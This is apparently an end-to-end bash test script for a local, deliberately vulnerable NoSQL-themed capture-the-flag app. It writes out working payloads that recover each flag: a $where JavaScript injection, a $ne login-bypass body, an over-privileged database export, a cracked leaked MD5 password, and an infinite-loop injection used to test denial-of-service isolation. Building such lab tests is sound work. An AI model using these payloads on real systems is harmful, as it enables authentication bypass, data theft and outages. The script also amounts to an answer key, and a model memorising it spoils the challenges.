#!/usr/bin/env bash
# End-to-end test of the CTF: run each exploit, recover its flag, check it via /submit,
# confirm a wrong flag is rejected, and confirm challenge isolation.
B=${CTF_URL:-http://127.0.0.1:5001}   # set CTF_URL to test a copy on another port
pass=0; fail=0
ok(){ echo "  PASS: $1"; pass=$((pass+1)); }
no(){ echo "  FAIL: $1"; fail=$((fail+1)); }
grepflag(){ grep -o 'CTF{[0-9a-f]*}' | head -1; }
check(){ # submit a flag, expect "Correct"
  local f="$1"; local r; r=$(curl -s -X POST "$B/submit" --data-urlencode "flag=$f")
  echo "$r" | grep -q "Correct!" && ok "submit accepts $f" || no "submit rejected $f"
}

echo "== Challenge 1: \$where injection"
C1=$(curl -sG "$B/c1/search" --data-urlencode "q=') || true || ('" | grepflag)
echo "  recovered: $C1"; [ -n "$C1" ] && ok "c1 flag recovered" || no "c1 no flag"; check "$C1"

echo "== Challenge 2: NoSQL login bypass"
C2=$(curl -s -X POST "$B/c2/login" -H 'Content-Type: application/json' \
      -d '{"username":{"$ne":null},"password":{"$ne":null}}' | grepflag)
echo "  recovered: $C2"; [ -n "$C2" ] && ok "c2 flag recovered" || no "c2 no flag"; check "$C2"

echo "== Challenge 3: over-privileged export of the secret DB"
C3=$(curl -sG "$B/c3/export" --data-urlencode "db=ctf_c3_secret" --data-urlencode "collection=employees" | grepflag)
echo "  recovered: $C3"; [ -n "$C3" ] && ok "c3 flag recovered" || no "c3 no flag"; check "$C3"

echo "== Challenge 4: leaky profile + weak MD5 -> login"
PROF=$(curl -sG "$B/c4/profile" --data-urlencode "username=isabella7")
echo "  profile leaks: $(echo "$PROF" | grep -o 'password_md5[^,]*')"
# "crack": md5(sunshine) is the leaked hash; log in with the cracked password to get the flag
C4=$(curl -s -X POST "$B/c4/login" -H 'Content-Type: application/json' \
      -d '{"username":"isabella7","password":"sunshine"}' | grepflag)
echo "  recovered: $C4"; [ -n "$C4" ] && ok "c4 flag recovered" || no "c4 no flag"; check "$C4"

echo "== Challenge 5: unbounded query reaches the buried order"
C5=$(curl -sG "$B/c5/orders" --data-urlencode "limit=0" | grepflag)
echo "  recovered: $C5"; [ -n "$C5" ] && ok "c5 flag recovered" || no "c5 no flag"; check "$C5"
# and a bounded query should NOT reach it
BOUND=$(curl -sG "$B/c5/orders" --data-urlencode "limit=20" | grepflag)
[ -z "$BOUND" ] && ok "c5 bounded query hides the flag" || no "c5 bounded query leaked it"

echo "== Wrong flag is rejected"
r=$(curl -s -X POST "$B/submit" --data-urlencode "flag=CTF{000000000000000000000000}")
echo "$r" | grep -q "Not correct" && ok "wrong flag rejected" || no "wrong flag not rejected"

echo "== Isolation: challenge 3's login cannot read other challenges or the flag hashes"
for tgt in "ctf_c1 products" "ctf_c2 users" "ctf_c4 users" "ctf_c5 orders" "ctf_meta challenges"; do
  set -- $tgt
  r=$(curl -sG "$B/c3/export" --data-urlencode "db=$1" --data-urlencode "collection=$2")
  if echo "$r" | grep -qi 'not authorized\|error'; then ok "c3 blocked from $1.$2"
  else no "c3 READ $1.$2 -> $(echo "$r" | head -c 120)"; fi
done

echo "== Browser pages"
code(){ curl -s -o /dev/null -w '%{http_code}' "$@"; }
expect(){ [ "$2" = "$3" ] && ok "$1" || no "$1 (wanted $2, got $3)"; }
ALL=""
for p in / /c1 /c2 /c3 /c4 /c5 /static/ctf.js /static/style.css; do
  expect "GET $p" 200 "$(code "$B$p")"; ALL="$ALL$(curl -s "$B$p")"
done
expect "unknown challenge page" 404 "$(code "$B/c6")"
echo "$ALL" | grep -qE 'ctf_c3_secret|isabella7|sunshine|CTF\{[0-9a-f]' && no "pages contain a spoiler" || ok "pages contain no spoilers"

echo "== Browser helpers show only their own challenge"
CAT=$(curl -s "$B/c3/catalog" | tr -d ' \n')
echo "$CAT" | grep -q '"ctf_c3","ctf_c3_secret"' && ok "c3 catalog lists its two databases" || no "c3 catalog: $CAT"
echo "$CAT" | grep -qE 'ctf_(c1|c2|c4|c5|meta)' && no "c3 catalog shows other challenges" || ok "c3 catalog hides other challenges"
expect "c3 catalog refused for ctf_c1" 403 "$(code "$B/c3/catalog?db=ctf_c1")"
U=$(curl -s "$B/c4/users")
echo "$U" | grep -q '"username"' && ! echo "$U" | grep -qi 'md5' && ok "c4 directory has no hashes" || no "c4 directory"

echo "== Flag box on each page"
verify(){ curl -s -X POST "$B/c$1/verify" -H 'Content-Type: application/json' -d "{\"flag\":\"$2\"}" | tr -d ' '; }
for n in 1 2 3 4 5; do
  v="C$n"; verify $n "${!v}" | grep -q '"result":"correct"' && ok "c$n page accepts its flag" || no "c$n page rejected its flag"
done
verify 1 "$C2" | grep -q '"result":"other"' && ok "c1 page rejects c2's flag" || no "c1 page and c2's flag"
verify 1 "CTF{0}" | grep -q '"result":"wrong"' && ok "c1 page rejects a wrong flag" || no "c1 page and a wrong flag"

echo "== Bad input gives a clean error, not a crash"
expect "c5 negative limit" 400 "$(code "$B/c5/orders?limit=-5")"
expect "c5 text limit" 400 "$(code "$B/c5/orders?limit=abc")"
expect "c3 invalid name" 400 "$(code -G "$B/c3/export" --data-urlencode 'db=a b')"
expect "c2 non-object body" 400 "$(code -X POST "$B/c2/login" -d '[1]')"
expect "verify non-string flag" 400 "$(code -X POST "$B/c1/verify" -d '{"flag":1}')"

echo "== A stuck search in challenge 1 does not stop the others"
T=$(mktemp -d)
for i in 1 2 3 4; do
  curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -m 20 -G "$B/c1/search" \
    --data-urlencode "q=') || (function(){while(true){}})() || ('" > "$T/$i" &
done
sleep 0.5
for u in "/c3/export" "/c4/users" "/c5/orders?limit=0"; do
  expect "$u during stuck searches" 200 "$(code -m 5 "$B$u")"
done
expect "c2 login during stuck searches" 401 "$(code -m 5 -X POST "$B/c2/login" -d '{"username":"x","password":"y"}')"
wait
cat "$T"/* | awk '$1!=503 || $2>8 {bad=1} END{exit bad}' && ok "stuck searches were stopped (503)" || no "stuck searches: $(cat "$T"/* | tr '\n' ';')"
rm -r "$T"
expect "c1 works again afterwards" 200 "$(code "$B/c1/search?q=laptops")"

echo
echo "RESULT: $pass passed, $fail failed"
